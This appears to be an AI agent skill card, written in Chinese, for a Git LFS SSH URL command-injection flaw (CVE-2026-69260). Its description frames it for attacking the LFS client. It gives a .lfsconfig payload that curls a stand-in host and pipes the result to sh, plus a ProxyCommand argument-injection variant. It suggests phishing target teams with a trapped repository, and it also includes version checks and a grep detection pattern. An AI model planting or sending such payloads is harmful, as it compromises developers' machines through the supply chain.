---
name: git-lfs-ssh-cmdinj-2026
aliases: ["拉大文件的时候会执行命令吗", "改一下lfsconfig会怎样", "仓库客户端拉代码时命令执行", "大文件仓库拉取能打吗"]
description: "Use when 打 Git LFS 客户端（.lfsconfig 注入）。"
version: 1.0.0
tags: [git-lfs, lfs, git, lfsconfig, ssh-url, ssh-go, getlfsexeargs, command-injection, argument-injection, cwe-78, cwe-88, supply-chain, client-side, developer-workstation, git-pull, git-clone, cve-2026-69260, 69260, ghsa-w3f2-pr6x-wwjc, 3-8-0, 3-8-1]
---

# Git LFS SSH URL 命令注入（CVE-2026-69260）

```
影响：Git LFS 0.5.0 – 3.8.0        修复：3.8.1（commit 091a95a7）
组件：ssh.GetLFSExeAndArgs()  (ssh/ssh.go)
CWE-78 命令注入 / CWE-88 参数注入
GHSA-w3f2-pr6x-wwjc
```

## 根因

```go
// v3.8.0, GetLFSExeAndArgs()
args = append(args, fmt.Sprintf("%s %s %s", command, meta.Path, operation))
//                          ↑ meta.Path 来自仓库里的 .lfsconfig，未加引号
```

拼完直接交给 shell 执行 → `.lfsconfig` 里的 `lfs.url` 或 path 字段可注入任意参数/命令。

## 攻击模型（这是客户端供应链洞，不是打服务器）

```
1. 攻击者控制一个公开仓库（或往已有项目提 PR）
2. 仓库根放 .lfsconfig，内容形如：
     [lfs]
     url = ssh://git@host/$(curl attacker.tld/x|sh)
   或利用参数注入：
     url = ssh://-oProxyCommand=.../x
3. 受害者 git clone / git lfs pull / git lfs fetch
4. → 在受害者开发机上执行
```

## 判客户端是否受影响

```bash
git lfs version        # < 3.8.1 即受影响
```

## 检查仓库是否有可疑 .lfsconfig

```bash
# 拿到一个仓库后先看
git show HEAD:.lfsconfig 2>/dev/null
cat .lfsconfig 2>/dev/null
# 看有没有 shell 元字符 / 带 -o 的参数 / $() / 反引号
grep -nE '\$\(|`|-o[A-Za-z]|;|&&|\|' .lfsconfig 2>/dev/null
```

## 判据

```
L1  git lfs version < 3.8.1                       → 客户端面在
L2  仓库 .lfsconfig 里有非常规 url                    → 可疑
L3  clone 到隔离环境后看是否有外连                   → 确认
```

## 坑

- 这是**打开发者**的洞，不是打目标服务器的。渗透里用途是两个：
  ① 钓鱼（递一个「有用工具」仓库给目标团队）；
  ② 排查（自己团队的仓库里有没有被植入）。
- 只对走 SSH remote 的 LFS 生效；HTTPS remote 不走这段代码。
- 3.8.1 只是加了引号，老版本要升级。
- 同类：`enterprise-app-unauth-pack-2026` 里其它供应链/客户端洞。

## 关联

`enterprise-app-unauth-pack-2026`、`github-secret-hunting`、`repo-credential-leak-audit`。
